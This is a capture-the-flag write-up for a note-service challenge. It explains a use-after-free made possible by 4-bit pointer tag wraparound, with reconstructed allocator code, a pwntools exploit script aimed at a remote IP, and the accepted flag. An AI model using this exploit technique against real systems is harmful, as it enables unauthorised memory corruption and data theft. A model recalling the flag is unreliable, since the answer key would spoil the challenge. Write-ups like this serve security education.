# Micro Notes: solving path

[Russian original](solve.ru.md) | [Challenge overview](README.md)

## 0. Plan

The provided TCP note service is spawned via `socat` for each connection. Its menu reads:

```text
1. Add Note
2. Edit Note
3. Read Note
4. Delete Note
5. Exit
6. Sync
```

On startup, the process reads `flag.txt` into a global variable and initializes a custom allocator with **4-bit tagged pointers**. The `notes` array has 20 entries, numbered 0–19. The `Sync` menu option copies the saved flag into a heap allocation.

The bug is **use-after-free enabled by tag wraparound**. The allocator embeds a four-bit tag in the pointer's highest nibble and increments the slot's tag modulo 16 when freeing memory. After sixteen successive allocations and frees of the *same* chunk, the tag returns to its initial value, making an old stale pointer pass validation.

The exploit flow is therefore:

1. Reverse `taginit`, `tagmalloc`, `tagfree`, `tagcheck` and the notes menu.
2. Force the same freed chunk to be reused in sixteen add/delete cycles, numbered 0–15.
3. Invoke `Sync` to put the flag into that reused allocation.
4. `Read Note 0` through the stale pointer, now valid again.

## 1. Tagged allocator

The source write-up reconstructs the relevant allocator behavior from disassembly of `assets/chall`:

```c
// Four tag bits occupy the pointer's highest nibble.
void *tagmalloc(size_t size) {
    void *p = alloc_chunk(size);
    slot = slot_lookup(p);          // slot_array[60]
    if (slot->tag == 0) slot->tag = gen_tag();
    return (void*)((uintptr_t)p | ((uintptr_t)slot->tag << 60));
}

void tagfree(void *ptr) {
    void *p = ptr & 0x0fffffffffffffffULL;
    slot = slot_lookup(p);
    if ((ptr >> 60) != slot->tag) die("UAF detected!");
    slot->tag = (slot->tag + 1) & 0xf;  // wraps after sixteen frees
    free_chunk(p);
}
```

The `notes[i]` entries hold **tagged** pointers, not raw chunk addresses. Data accesses strip the high tag bits using `ptr & 0x0fffffffffffffff`. `tagfree` verifies the tag, increments it modulo sixteen and returns the chunk to the free list. `tagcheck` similarly checks the tag during read/edit; a mismatch aborts execution.

Crucially, `Delete Note` frees the allocation but **does not clear the pointer in the notes array**, leaving a stale reference.

## 2. Why exactly sixteen cycles?

With a four-bit tag, the state space is `0..15`. Every free changes the tag:

```text
X: tag 0 -> free -> tag 1 -> allocate -> free -> tag 2
   ... -> free -> tag 0
```

If the same chunk `X` is allocated and freed 16 times, the tag makes a full cycle and returns to the original one. The first pointer `notes[0] = X|0` remains in the notes array and becomes indistinguishable from a valid pointer to the current allocation.

The custom allocator returns the same chunk address when each add is immediately followed by a delete. This reuse is what makes the tag cycles accumulate on one slot rather than on unrelated allocations.

## 3. Exploit sequence

For each `i=0..15`:

1. Select `1. Add Note`, use index `i`, and fill the note with `A`.
2. Select `4. Delete Note` with that index, freeing the just-allocated chunk.

After the sixteenth free, the chunk is free and the tag has wrapped to the old value.

Next:

3. Select `6. Sync`. This allocates a **0x50-byte** chunk and copies 80 bytes from the global `flag`. The allocator reuses `X`, placing the secret at the address still referenced by `notes[0]`.
4. Select `3. Read Note` and index `0`. Because its stale tag now matches the slot, `tagcheck` accepts it; the server writes the 0x50 bytes beginning at `X`.

The output starts with `content> `, followed by the flag and zero padding, because the service writes a fixed number of bytes rather than stopping at the first NUL.

## 4. Local reproduction

With a local `flag.txt` set to `bi0sctf{TESTFLAG}`, the same sequence returned:

```text
content> bi0sctf{TESTFLAG}\x00\x00 ... \x00
```

This verifies both conditions: the `Sync` allocation recycled the chunk, and the stale pointer passed the tag check.

## 5. Original remote exploit

The included `scripts/exploit.py` was used against the live challenge (replace the port for a new instance). The source write-up shows the following core sequence using pwntools:

```python
from pwn import remote, context
context.log_level = "error"
r = remote("3.111.13.29", PORT)
for i in range(16):
    r.sendlineafter(b">>", b"1")
    r.sendlineafter(b"index:", str(i).encode())
    r.sendlineafter(b"note:", b"A")
    r.sendlineafter(b">>", b"4")
    r.sendlineafter(b"index:", str(i).encode())
r.sendlineafter(b">>", b"6")
r.sendlineafter(b">>", b"3")
r.sendlineafter(b"index:", b"0")
data = r.recvuntil(b"MENU", timeout=5)
print(data[:200])
r.close()
```

The original code has the precise connection and I/O handling. The recorded live output:

```text
content> bi0sctf{ZMetJ8TIVMvF2E/tTn/LQA==}\x00\x00...
```

## 6. Submission and flag

The flag was submitted through `https://ctf.bi0s.in/challenge/17`. The saved GraphQL response confirms:

```json
{"data":{"submitFlag":{"isAccepted":true,"isLogged":true,
"isDuplicate":false,"points":100,"attemptsLeft":null}}}
```

**Accepted flag:**

```text
bi0sctf{ZMetJ8TIVMvF2E/tTn/LQA==}
```

The lesson is that a finite-width pointer tag is not a permanent guarantee against use-after-free: wraparound can revive an otherwise invalid stale pointer, particularly when the application retains freed references.
